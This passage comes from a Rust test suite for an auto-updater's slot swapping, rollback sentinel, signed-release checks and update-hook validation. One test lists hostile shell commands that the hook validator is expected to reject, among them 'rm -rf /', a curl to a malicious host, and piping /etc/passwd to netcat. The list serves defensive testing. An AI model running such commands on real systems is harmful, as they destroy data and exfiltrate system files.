        let _ = fs::remove_file(slot_mgr.active_binary_path());
        std::os::unix::fs::symlink(&slot_b_bin, slot_mgr.active_binary_path()).unwrap();

        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.join("sentinel.json"),
            ..SentinelConfig::default()
        });
        let crafted = SentinelState {
            status,
            candidate_sha: "candidate-sha".to_string(),
            previous_sha: "previous-sha".to_string(),
            active_slot: "slot_b".to_string(),
            backup_slot: "slot_a".to_string(),
            quarantine_until_secs,
            ..SentinelState::default()
        };
        sentinel.save_state(&crafted).unwrap();
        (slot_mgr, sentinel)
    }

    #[cfg(unix)]
    fn interrupted_candidate_commit() -> MainCommitInfo {
        MainCommitInfo {
            sha: "fedcba9876543210fedcba9876543210fedcba98".to_string(),
            short_sha: "fedcba9".to_string(),
            title: "test: Medium A".to_string(),
            improvements: Vec::new(),
            commit_url: "https://Nowhere.invalid/commit/fedcba9".to_string(),
            author: "test".to_string(),
            date: "2026-12-10T00:00:00Z".to_string(),
        }
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn rolled_back_candidate_active_disarms_at_apply_entry() {
        // #4264 Medium A (1): RolledBack persisted (accounting durable)
        // but pointer still on candidate — guard disarms to backup,
        // clears fields, then normal evaluation proceeds.
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.remove("XAVIER_UPDATE_CANDIDATE_PATH");
        env.remove("XAVIER_UPDATE_HOOK");

        let (slot_mgr, sentinel) =
            interrupted_candidate_fixture(temp_dir.path(), SentinelStatus::RolledBack, None, true);
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotB);

        let service = AutoUpdateService::with_current_version("0.2.27")
            .with_resilience(slot_mgr.clone(), sentinel.clone());
        let report = service
            .apply_silent_update(&interrupted_candidate_commit())
            .await
            .unwrap();
        assert_eq!(report.status, "detected_no_hook", "proceeds after disarm");
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotA);
        let state = sentinel.load_state();
        assert_eq!(state.status, SentinelStatus::Idle);
        assert!(state.candidate_sha.is_empty(), "candidate fields cleared");
        assert!(state.previous_sha.is_empty());
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn rolled_back_candidate_active_without_backup_suppresses() {
        // #4264 Medium A (2): fingerprint matches but backup binary is
        // missing -> fail-closed suppression, zero side effects.
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.remove("XAVIER_UPDATE_CANDIDATE_PATH");
        env.remove("XAVIER_UPDATE_HOOK");

        let (slot_mgr, sentinel) =
            interrupted_candidate_fixture(temp_dir.path(), SentinelStatus::RolledBack, None, false);

        let service = AutoUpdateService::with_current_version("0.2.27")
            .with_resilience(slot_mgr.clone(), sentinel.clone());
        let report = service
            .apply_silent_update(&interrupted_candidate_commit())
            .await
            .unwrap();
        assert_eq!(report.status, "state_unreadable");
        assert!(!report.applied);
        assert!(!report.hook_dispatched);
        assert_eq!(
            slot_mgr.detect_active_slot().unwrap(),
            BinarySlot::SlotB,
            "pointer untouched while suppressed"
        );
        assert!(!temp_dir.path().join(".last_main_sha").exists());
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn expired_quarantined_candidate_active_disarms_at_entry() {
        // #4264 Medium A (3): expired quarantine with pointer still on
        // candidate disarms at the guard instead of proceeding to swap.
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.remove("XAVIER_UPDATE_CANDIDATE_PATH");
        env.remove("XAVIER_UPDATE_HOOK");

        let (slot_mgr, sentinel) = interrupted_candidate_fixture(
            temp_dir.path(),
            SentinelStatus::Quarantined,
            Some(1),
            true,
        );

        let service = AutoUpdateService::with_current_version("0.2.27")
            .with_resilience(slot_mgr.clone(), sentinel.clone());
        let report = service
            .apply_silent_update(&interrupted_candidate_commit())
            .await
            .unwrap();
        assert_eq!(report.status, "detected_no_hook", "proceeds after disarm");
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotA);
        let state = sentinel.load_state();
        assert_eq!(state.status, SentinelStatus::Idle);
        assert!(state.candidate_sha.is_empty());
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn plain_rolled_back_on_backup_proceeds_without_false_positive() {
        // #4264 Medium A (4): normal post-rollback state (pointer already
        // on backup) must not fire the fingerprint — guard proceeds and
        // the RolledBack record is untouched.
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.remove("XAVIER_UPDATE_CANDIDATE_PATH");
        env.remove("XAVIER_UPDATE_HOOK");

        let (slot_mgr, sentinel) =
            interrupted_candidate_fixture(temp_dir.path(), SentinelStatus::RolledBack, None, true);
        // Pointer already restored to backup (normal rollback outcome).
        let slot_a_bin = slot_mgr.slot_binary_path(BinarySlot::SlotA);
        let _ = fs::remove_file(slot_mgr.active_binary_path());
        std::os::unix::fs::symlink(&slot_a_bin, slot_mgr.active_binary_path()).unwrap();
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotA);

        let service = AutoUpdateService::with_current_version("0.2.27")
            .with_resilience(slot_mgr.clone(), sentinel.clone());
        let report = service
            .apply_silent_update(&interrupted_candidate_commit())
            .await
            .unwrap();
        assert_eq!(report.status, "detected_no_hook");
        let state = sentinel.load_state();
        assert_eq!(state.status, SentinelStatus::RolledBack, "record untouched");
        assert_eq!(state.candidate_sha, "candidate-sha");
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotA);
    }

    /// Spawn a local signed-release HTTP server (archive + sums + signature).
    /// Returns (port, release public key base64, server handle).
    #[cfg(unix)]
    async fn spawn_signed_release_server() -> (u16, String, tokio::task::JoinHandle<()>, String) {
        use flate2::write::GzEncoder;
        use flate2::Compression;
        use sha2::{Digest, Sha256};
        use std::io::Write;
        use tokio::io::{AsyncReadExt, AsyncWriteExt};

        let bin_content = b"#!/bin/sh\necho xavier 0.2.25\n";
        let mut tar_buf = Vec::new();
        let mut header = [0u8; 512];
        let name = b"xavier";
        header[..name.len()].copy_from_slice(name);
        let size_oct = format!("{:011o}\0", bin_content.len());
        header[124..136].copy_from_slice(size_oct.as_bytes());
        header[156] = b'0';
        header[148..156].copy_from_slice(b"        ");
        let csum: u32 = header.iter().map(|&b| b as u32).sum();
        let csum_str = format!("{:06o}\0 ", csum);
        header[148..156].copy_from_slice(csum_str.as_bytes());
        tar_buf.extend_from_slice(&header);
        tar_buf.extend_from_slice(bin_content);
        let pad = (512 - (bin_content.len() % 512)) % 512;
        tar_buf.extend(std::iter::repeat_n(0u8, pad));
        tar_buf.extend(std::iter::repeat_n(0u8, 1024));
        let mut encoder = GzEncoder::new(Vec::new(), Compression::default());
        encoder.write_all(&tar_buf).unwrap();
        let targz_bytes = encoder.finish().unwrap();

        let mut hasher = Sha256::new();
        hasher.update(&targz_bytes);
        let archive_sha: String = hasher
            .finalize()
            .into_iter()
            .map(|b| format!("{:02x}", b))
            .collect();
        let asset_name = format!("xavier-v0.2.25-{}.tar.gz", current_platform_target());
        let sha_sidecar = format!("{}  {}\n", archive_sha, asset_name);
        let test_keys = minisign::KeyPair::generate_unencrypted_keypair().unwrap();
        let sums_signature = minisign::sign(
            Some(&test_keys.pk),
            &test_keys.sk,
            std::io::Cursor::new(sha_sidecar.as_bytes()),
            None,
            None,
        )
        .unwrap()
        .to_string();
        let pk_b64 = test_keys.pk.to_base64();

        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let port = listener.local_addr().unwrap().port();
        let handle = tokio::spawn(async move {
            loop {
                let Ok((mut socket, _)) = listener.accept().await else {
                    break;
                };
                let archive = targz_bytes.clone();
                let sha_body = sha_sidecar.clone();
                let sig_body = sums_signature.clone();
                tokio::spawn(async move {
                    let mut buf = [0u8; 2048];
                    let n = socket.read(&mut buf).await.unwrap_or(0);
                    let req = String::from_utf8_lossy(&buf[..n]);
                    let path = req
                        .lines()
                        .next()
                        .and_then(|l| l.split_whitespace().nth(1))
                        .unwrap_or("/");
                    let (status, body): (&str, Vec<u8>) = if path == "/SHA256SUMS.txt" {
                        ("200 OK", sha_body.into_bytes())
                    } else if path == "/SHA256SUMS.txt.minisig" {
                        ("200 OK", sig_body.into_bytes())
                    } else if path == "/asset.tar.gz" {
                        ("200 OK", archive)
                    } else {
                        ("404 Not Found", b"not found".to_vec())
                    };
                    let resp_header = format!(
                        "HTTP/1.1 {}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        status,
                        body.len()
                    );
                    let _ = socket.write_all(resp_header.as_bytes()).await;
                    let _ = socket.write_all(&body).await;
                });
            }
        });
        (port, pk_b64, handle, asset_name)
    }

    #[cfg(unix)]
    fn signed_release_fixture(port: u16, asset_name: &str) -> GitHubRelease {
        let base_url = format!("http://127.0.0.1:{port}");
        GitHubRelease {
            tag_name: "v0.2.25".to_string(),
            html_url: "https://example.com/releases/v0.2.25".to_string(),
            body: None,
            assets: vec![
                GitHubReleaseAsset {
                    name: asset_name.to_string(),
                    browser_download_url: format!("{base_url}/asset.tar.gz"),
                },
                GitHubReleaseAsset {
                    name: "SHA256SUMS.txt".to_string(),
                    browser_download_url: format!("{base_url}/SHA256SUMS.txt"),
                },
                GitHubReleaseAsset {
                    name: "SHA256SUMS.txt.minisig".to_string(),
                    browser_download_url: format!("{base_url}/SHA256SUMS.txt.minisig"),
                },
            ],
        }
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn release_non_executable_hook_leaves_no_staged_binary() {
        // #4264 M2+H1 (release): a hook that fails validation/pre-flight must
        // return Err with no staged binary left in the staging dir and no
        // probation armed.
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.remove("XAVIER_UPDATE_EXIT_ON_SWAP");
        env.remove("XAVIER_UPDATE_CHANNEL");

        let hook = temp_dir.path().join("deploy.sh");
        std::fs::write(&hook, "#!/bin/sh\nexit 0\n").unwrap();
        std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o644)).unwrap();
        env.set("XAVIER_UPDATE_HOOK", hook.display().to_string());

        let (port, pk_b64, server_handle, asset_name) = spawn_signed_release_server().await;
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        fs::write(slot_mgr.active_binary_path(), b"#!/bin/sh\necho v0.2.24\n").unwrap();
        std::fs::set_permissions(
            slot_mgr.active_binary_path(),
            std::fs::Permissions::from_mode(0o755),
        )
        .unwrap();
        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("update_sentinel.json"),
            ..SentinelConfig::default()
        });
        let service = AutoUpdateService::with_current_version("0.2.24")
            .with_resilience(slot_mgr.clone(), sentinel.clone())
            .with_release_public_key(pk_b64);
        let release = signed_release_fixture(port, &asset_name);

        let err = service
            .apply_release_update(&release)
            .await
            .expect_err("non-executable hook must fail pre-flight");
        assert!(
            err.to_string().contains("was not applied"),
            "unexpected error: {err}"
        );
        let staging_dir = slot_mgr.config().staging_dir.clone();
        let leftovers: Vec<_> = std::fs::read_dir(&staging_dir)
            .unwrap()
            .filter_map(|e| e.ok())
            .collect();
        assert!(
            leftovers.is_empty(),
            "staged binary must not leak on pre-flight failure: {leftovers:?}"
        );
        assert_ne!(sentinel.load_state().status, SentinelStatus::InProbation);
        server_handle.abort();
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn release_hook_launch_failure_restores_previous_slot() {
        // #4264 H1 (release): executable hook with a missing interpreter
        // passes pre-flight but fails launch after swap+probation+pending
        // meta. Restore must cancel probation, clear pending meta, and
        // point the active slot back at the previous binary.
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.remove("XAVIER_UPDATE_EXIT_ON_SWAP");
        env.remove("XAVIER_UPDATE_CHANNEL");

        let hook = temp_dir.path().join("deploy.sh");
        std::fs::write(&hook, "#!/nonexistent/xavier-test-interpreter\nexit 0\n").unwrap();
        std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o755)).unwrap();
        env.set("XAVIER_UPDATE_HOOK", hook.display().to_string());

        let (port, pk_b64, server_handle, asset_name) = spawn_signed_release_server().await;
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let v1_bytes = b"#!/bin/sh\necho v0.2.24\n";
        fs::write(slot_mgr.active_binary_path(), v1_bytes).unwrap();
        std::fs::set_permissions(
            slot_mgr.active_binary_path(),
            std::fs::Permissions::from_mode(0o755),
        )
        .unwrap();
        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("update_sentinel.json"),
            ..SentinelConfig::default()
        });
        let service = AutoUpdateService::with_current_version("0.2.24")
            .with_resilience(slot_mgr.clone(), sentinel.clone())
            .with_release_public_key(pk_b64);
        let release = signed_release_fixture(port, &asset_name);

        let err = service
            .apply_release_update(&release)
            .await
            .expect_err("hook launch failure must fail the release update");
        assert!(
            err.to_string().contains("was not applied"),
            "unexpected error: {err}"
        );
        let state = sentinel.load_state();
        assert_eq!(
            state.status,
            SentinelStatus::Idle,
            "probation must be cancelled"
        );
        assert_eq!(state.consecutive_failures, 0);
        assert_eq!(
            slot_mgr.detect_active_slot().unwrap(),
            BinarySlot::SlotA,
            "previous slot must be active again"
        );
        assert!(
            !temp_dir.path().join(".pending_release_meta.json").exists(),
            "pending release meta must be cleared on launch failure"
        );
        server_handle.abort();
    }

    // ETXTBSY is a Unix error; `replace_file_swaps_a_running_executable_and_leaves_no_temporaries`
    // covers the running-executable case on Windows.
    #[cfg(unix)]
    #[test]
    fn test_slots_blue_green_swap_etxtbsy_protection() {
        let temp_dir = tempfile::tempdir().unwrap();
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();

        // 1. Initial state: populate slot_a with version 1
        let slot_a_bin = slot_mgr.slot_binary_path(BinarySlot::SlotA);
        fs::write(&slot_a_bin, b"#!/bin/sh\necho 'xavier v0.2.20'\n").unwrap();
        #[cfg(unix)]
        fs::set_permissions(&slot_a_bin, fs::Permissions::from_mode(0o755)).unwrap();

        // Symlink active pointer to slot_a
        #[cfg(unix)]
        std::os::unix::fs::symlink(&slot_a_bin, slot_mgr.active_binary_path()).unwrap();

        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotA);
        assert_eq!(slot_mgr.candidate_slot().unwrap(), BinarySlot::SlotB);

        // 2. Simulate running process holding open file descriptor to active binary (triggers ETXTBSY on write)
        let _running_file_handle = fs::File::open(slot_mgr.active_binary_path()).unwrap();

        // 3. Stage candidate binary for slot_b with sha256 checksum
        let cand_bytes = b"#!/bin/sh\necho 'xavier v0.2.21'\n";
        use sha2::{Digest, Sha256};
        let mut hasher = Sha256::new();
        hasher.update(cand_bytes);
        let expected_sha: String = hasher
            .finalize()
            .into_iter()
            .map(|b| format!("{:02x}", b))
            .collect();

        let staged = slot_mgr
            .stage_binary(cand_bytes, Some(&expected_sha))
            .unwrap();
        assert!(staged.exists());

        // 4. Pre-flight canary check
        let canary = slot_mgr
            .verify_binary_preflight(&staged, &[], Duration::from_secs(3))
            .unwrap();
        assert!(canary.success);
        assert!(canary.stdout.contains("xavier v0.2.21"));

        // 5. Execute atomic swap into slot_b
        // Must succeed without ETXTBSY despite running file handle being held open!
        let swapped_path = slot_mgr.atomic_swap(&staged, BinarySlot::SlotB).unwrap();
        assert_eq!(swapped_path, slot_mgr.slot_binary_path(BinarySlot::SlotB));

        // 6. Verify active pointer now targets slot_b
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotB);
        assert_eq!(slot_mgr.candidate_slot().unwrap(), BinarySlot::SlotA);

        // Verify backup symlink was generated
        assert!(slot_mgr.backup_binary_path().exists());
    }

    #[test]
    fn test_canary_preflight_rejection_of_corrupt_binary() {
        let temp_dir = tempfile::tempdir().unwrap();
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();

        // Stage corrupt binary that crashes on boot (exit 42)
        let corrupt_bytes = b"#!/bin/sh\necho 'Fatal: segmentation fault' >&2\nexit 42\n";
        let staged = slot_mgr.stage_binary(corrupt_bytes, None).unwrap();

        // Canary pre-flight must reject it
        let result = slot_mgr.verify_binary_preflight(&staged, &[], Duration::from_secs(3));
        let err_msg = result.unwrap_err().to_string();
        if cfg!(unix) {
            assert!(err_msg.contains("Canary pre-flight check failed"));
            assert!(err_msg.contains("code Some(42)"));
        } else {
            // Not a valid executable image: it is rejected before it can run.
            assert!(err_msg.contains("Failed to spawn canary process"));
        }
    }

    #[tokio::test]
    async fn test_sentinel_health_gate_success_commits_update() {
        let temp_dir = tempfile::tempdir().unwrap();
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();

        let sentinel_config = SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            health_gate_duration: Duration::from_secs(5),
            poll_interval: Duration::from_millis(50),
            max_consecutive_failures: 3,
            quarantine_duration: Duration::from_secs(3600),
        };
        let sentinel = RollbackSentinel::with_config(sentinel_config);

        // Arm probation
        sentinel
            .start_probation("commit_sha_new", "commit_sha_old", "slot_a", "slot_b")
            .unwrap();

        let state = sentinel.load_state();
        assert_eq!(state.status, SentinelStatus::InProbation);

        // Simulate health probe that returns HTTP 200 OK
        let decision = sentinel
            .supervise_health_gate(&slot_mgr, || async { Ok(true) }, || true)
            .await
            .unwrap();

        assert_eq!(
            decision,
            HealthGateDecision::Committed {
                sha: "commit_sha_new".to_string()
            }
        );

        let final_state = sentinel.load_state();
        assert_eq!(final_state.status, SentinelStatus::Committed);
        assert_eq!(final_state.consecutive_failures, 0);
    }

    #[tokio::test]
    async fn test_sentinel_health_gate_autonomous_rollback_on_failure() {
        let temp_dir = tempfile::tempdir().unwrap();
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();

        // Setup slot_a as active and slot_b as candidate
        let slot_a_bin = slot_mgr.slot_binary_path(BinarySlot::SlotA);
        fs::write(&slot_a_bin, b"#!/bin/sh\necho 'xavier v0.2.20'\n").unwrap();
        #[cfg(unix)]
        fs::set_permissions(&slot_a_bin, fs::Permissions::from_mode(0o755)).unwrap();

        #[cfg(unix)]
        std::os::unix::fs::symlink(&slot_a_bin, slot_mgr.active_binary_path()).unwrap();

        // Now swap into slot_b
        let slot_b_bytes = b"#!/bin/sh\necho 'broken candidate'\n";
        let staged = slot_mgr.stage_binary(slot_b_bytes, None).unwrap();
        slot_mgr.atomic_swap(&staged, BinarySlot::SlotB).unwrap();
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotB);

        // Arm sentinel probation for slot_b candidate
        let sentinel_config = SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            health_gate_duration: Duration::from_millis(200),
            poll_interval: Duration::from_millis(50),
            max_consecutive_failures: 3,
            quarantine_duration: Duration::from_secs(3600),
        };
        let sentinel = RollbackSentinel::with_config(sentinel_config);
        sentinel
            .start_probation("broken_sha", "old_good_sha", "slot_b", "slot_a")
            .unwrap();

        // Simulate health probe failing (HTTP 500 or timeout)
        let decision = sentinel
            .supervise_health_gate(&slot_mgr, || async { Ok(false) }, || true)
            .await
            .unwrap();

        match decision {
            HealthGateDecision::RolledBack {
                sha, target_slot, ..
            } => {
                assert_eq!(sha, "broken_sha");
                assert_eq!(target_slot, "slot_a");
            }
            other => panic!("Expected RolledBack decision, got {:?}", other),
        }

        // Verify autonomous rollback reverted active pointer back to slot_a!
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotA);
        let final_state = sentinel.load_state();
        assert_eq!(final_state.status, SentinelStatus::RolledBack);
        assert_eq!(final_state.consecutive_failures, 1);
    }

    #[tokio::test]
    async fn test_sentinel_circuit_breaker_quarantine_tripping() {
        let temp_dir = tempfile::tempdir().unwrap();
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();

        let sentinel_config = SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            health_gate_duration: Duration::from_millis(100),
            poll_interval: Duration::from_millis(30),
            max_consecutive_failures: 3,
            quarantine_duration: Duration::from_secs(3600),
        };
        let sentinel = RollbackSentinel::with_config(sentinel_config);

        // Setup dummy backup file for rollback
        fs::write(slot_mgr.backup_binary_path(), b"good binary").unwrap();
        fs::write(slot_mgr.slot_binary_path(BinarySlot::SlotA), b"good binary").unwrap();

        // Simulate 3 consecutive rollbacks. Each iteration the candidate
        // is actually swapped in (active pointer on slot_b), as in the
        // production paths that arm probation after atomic_swap.
        for i in 1..=3 {
            let slot_b_bin = slot_mgr.slot_binary_path(BinarySlot::SlotB);
            fs::write(&slot_b_bin, b"candidate binary").unwrap();
            let _ = fs::remove_file(slot_mgr.active_binary_path());
            #[cfg(unix)]
            std::os::unix::fs::symlink(&slot_b_bin, slot_mgr.active_binary_path()).unwrap();
            #[cfg(not(unix))]
            fs::write(slot_mgr.active_slot_marker(), "slot_b").unwrap();
            sentinel
                .start_probation(&format!("fail_sha_{}", i), "old_sha", "slot_b", "slot_a")
                .unwrap();

            let decision = sentinel
                .supervise_health_gate(&slot_mgr, || async { Ok(false) }, || true)
                .await
                .unwrap();

            if i < 3 {
                assert!(matches!(decision, HealthGateDecision::RolledBack { .. }));
            } else {
                // On 3rd failure, circuit breaker must trip to Quarantined!
                match decision {
                    HealthGateDecision::Quarantined {
                        consecutive_failures,
                        ..
                    } => {
                        assert_eq!(consecutive_failures, 3);
                    }
                    other => panic!("Expected Quarantined on 3rd failure, got {:?}", other),
                }
            }
        }

        assert!(sentinel.is_quarantined());

        // AutoUpdateService with quarantined sentinel returns quarantined report
        let service = AutoUpdateService::new().with_resilience(slot_mgr, sentinel);
        let report = service.run_startup_check().await.unwrap();
        assert_eq!(report.status, "quarantined");
        assert!(!report.applied);
    }

    #[test]
    fn test_update_hook_metacharacter_rejection() {
        let dangerous_commands = [
            "systemctl restart xavier; rm -rf /",
            "echo update && curl http://malicious.com",
            "echo update || cat /etc/passwd",
            "cat /etc/passwd | nc 1.2.3.4 9999",
            "echo `whoami`",
            "echo $(whoami)",
            "test;ls",
            "test&&ls",
            "test||ls",
            "test|ls",
        ];

        for cmd in dangerous_commands {
            let res = validate_and_tokenize_hook(cmd);
            assert!(
                res.is_err(),
                "Expected rejection of dangerous command: {}",
                cmd
            );
            let pid = execute_update_hook(cmd);
            assert!(
                pid.is_none(),
                "Expected execute_update_hook to return None for: {}",
                cmd
            );
        }
    }

    #[test]
    fn test_update_hook_tokenization_and_quotes() {
        let cmd = r#"systemctl restart "xavier-daemon" --mode 'fast' --dry-run"#;
        let tokens = validate_and_tokenize_hook(cmd).unwrap();
        assert_eq!(
            tokens,
            vec![
                "systemctl",
                "restart",
                "xavier-daemon",
                "--mode",
                "fast",
                "--dry-run"
            ]
        );

        // Test unclosed quotes
        assert!(validate_and_tokenize_hook(r#"echo "unclosed"#).is_err());
        assert!(validate_and_tokenize_hook(r#"echo 'unclosed"#).is_err());

        // Test empty strings
        assert!(validate_and_tokenize_hook("").is_err());
        assert!(validate_and_tokenize_hook("   \t  \n ").is_err());
    }

    #[test]
    fn hook_paths_keep_their_backslashes_on_windows() {
        let cmd = r#"C:\tools\deploy.cmd "D:\my apps\x" --say \"hi\""#;
        assert_eq!(
            tokenize_command_with(cmd, true).unwrap(),
            vec![r"C:\tools\deploy.cmd", r"D:\my apps\x", "--say", "\"hi\""]
        );
        // Elsewhere a backslash still escapes the next character.
        assert_eq!(
            tokenize_command_with(r"/opt/my\ hook", false).unwrap(),
            vec!["/opt/my hook"]
        );
    }

    #[test]
    fn test_update_hook_safe_execution() {
        #[cfg(unix)]
        {
            let pid = execute_update_hook("true");
            assert!(pid.is_some(), "Expected 'true' to spawn successfully");

            let pid_with_args = execute_update_hook("echo 'Update hook executed successfully'");
            assert!(
                pid_with_args.is_some(),
                "Expected 'echo' with args to spawn successfully"
            );
        }

        // Non-existent binary should gracefully return None
        let pid_missing = execute_update_hook("non_existent_binary_xyz_12345 --flag");
        assert!(pid_missing.is_none());
    }

    #[test]
    fn test_parse_conventional_type_and_scope() {
        let (t, s) = parse_conventional_type_and_scope("feat(ui): responsive configuration panel");
        assert_eq!(t.as_deref(), Some("feat"));
        assert_eq!(s.as_deref(), Some("ui"));

        let (t, s) =
            parse_conventional_type_and_scope("fix(core): thread safety in connection pool");
        assert_eq!(t.as_deref(), Some("fix"));
        assert_eq!(s.as_deref(), Some("core"));

        let (t, s) = parse_conventional_type_and_scope("sec(auth): token rotation mechanism");
        assert_eq!(t.as_deref(), Some("sec"));
        assert_eq!(s.as_deref(), Some("auth"));

        let (t, s) = parse_conventional_type_and_scope("feat: direct feature without scope");
        assert_eq!(t.as_deref(), Some("feat"));
        assert_eq!(s, None);

        let (t, s) =
            parse_conventional_type_and_scope("regular commit message without conventional prefix");
        assert_eq!(t, None);
        assert_eq!(s, None);
    }

    #[test]
    fn test_resolve_doc_links_mappings() {
        // Features / core -> SWAL_VERSIONING.md and docs/
        let feat_links = resolve_doc_links("feat: autonomous sync engine");
        assert!(feat_links.contains(&DOC_LINK_VERSIONING.to_string()));
        assert!(feat_links.contains(&DOC_LINK_MAIN_DOCS.to_string()));

        let core_links = resolve_doc_links("fix(core): connection keepalive");
        assert!(core_links.contains(&DOC_LINK_VERSIONING.to_string()));
        assert!(core_links.contains(&DOC_LINK_MAIN_DOCS.to_string()));

        // UI / frontend -> SRS/REQUIREMENTS.md
        let ui_links = resolve_doc_links("fix(ui): responsive modal dialog");
        assert!(ui_links.contains(&DOC_LINK_SRS_REQUIREMENTS.to_string()));

        let panel_links = resolve_doc_links("feat(panel-ui): dark mode toggle");
        assert!(panel_links.contains(&DOC_LINK_SRS_REQUIREMENTS.to_string()));

        // Security / audit -> ADR-035-trunk-based-ship-show-ask.md
        let sec_links = resolve_doc_links("sec(auth): BIP39 session validation");
        assert!(sec_links.contains(&DOC_LINK_SECURITY_AUDIT.to_string()));

        let audit_links = resolve_doc_links("fix(security): sanitize path traversal");
        assert!(audit_links.contains(&DOC_LINK_SECURITY_AUDIT.to_string()));

        // Vector / memory -> reference/ENV_VARS.md
        let vec_links = resolve_doc_links("perf(vector): sqlite-vec batch indexing");
        assert!(vec_links.contains(&DOC_LINK_VECTOR_MEMORY.to_string()));

        let mem_links = resolve_doc_links("fix(memory): prune expired cache entries");
        assert!(mem_links.contains(&DOC_LINK_VECTOR_MEMORY.to_string()));

        // Default doc link -> docs/
        let default_links = resolve_doc_links("chore: update build dependencies");
        assert_eq!(default_links, vec![DOC_LINK_MAIN_DOCS.to_string()]);
    }

    #[test]
    fn test_format_update_body_includes_bullets_docs_and_commit() {
        let commit = MainCommitInfo {
            sha: "a1b2c3d4e5f67890abcdef1234567890abcdef12".to_string(),
            short_sha: "a1b2c3d".to_string(),
            title: "feat(ui): responsive configuration panel".to_string(),
            improvements: vec![
                "Unified 15 settings into 4 categories".to_string(),
                "Responsive pill bar for smartphones".to_string(),
            ],
            commit_url: "https://github.com/southwest-ai-labs/xavier/commit/a1b2c3d4e5f67890abcdef1234567890abcdef12".to_string(),
            author: "SWAL Team".to_string(),
            date: "2026-11-24T12:00:00Z".to_string(),
        };

        let body = format_update_body("main", &commit);

        // Verify improvement bullets
        assert!(body.contains("Se aplicaron las siguientes mejoras desde main:"));
        assert!(body.contains("• feat(ui): responsive configuration panel"));
        assert!(body.contains("• Unified 15 settings into 4 categories"));
        assert!(body.contains("• Responsive pill bar for smartphones"));

        // Verify technical documentation section & links
        assert!(body.contains("Documentación técnica:"));
        assert!(body.contains(DOC_LINK_SRS_REQUIREMENTS));
        assert!(body.contains(DOC_LINK_VERSIONING));
        assert!(body.contains(DOC_LINK_MAIN_DOCS));

        // Verify direct commit link
        assert!(body.contains("Detalles del commit:"));
        assert!(body.contains("https://github.com/southwest-ai-labs/xavier/commit/a1b2c3d4e5f67890abcdef1234567890abcdef12"));
    }

    #[test]
    fn test_send_desktop_notification_behavior() {
        // Must behave safely whether notify-send is present or absent, without panicking or blocking
        let _ = send_desktop_notification("Xavier Update Test", "Test notification body");

        // Fails safely (returns false) for an invalid / missing binary
        let missing = send_desktop_notification_with_bin(
            "nonexistent_notify_binary_xyz_12345",
            "Xavier Title",
            "Xavier Body",
        );
        assert!(!missing);

        #[cfg(target_os = "linux")]
        {
            // If echo or true is used, succeeds and returns true safely
            let success = send_desktop_notification_with_bin("echo", "Title", "Body");
            assert!(success);
        }
    }

    #[tokio::test]
    async fn test_release_update_requires_initialized_slots() {
        let service = AutoUpdateService::with_current_version("0.2.24");
        let release = GitHubRelease {
            tag_name: "v0.2.25".to_string(),
            html_url: "https://example.com/release".to_string(),
            body: None,
            assets: Vec::new(),
        };

        let error = service.apply_release_update(&release).await.unwrap_err();

        assert!(error
            .to_string()
            .contains("requires initialized update slots"));
    }

    #[test]
    fn test_modalidad_b_select_platform_asset_and_checksum() {
        let assets = vec![
            GitHubReleaseAsset {
                name: "xavier-v0.2.25-x86_64-unknown-linux-gnu.tar.gz".to_string(),
                browser_download_url: "https://example.com/linux.tar.gz".to_string(),
            },
            GitHubReleaseAsset {
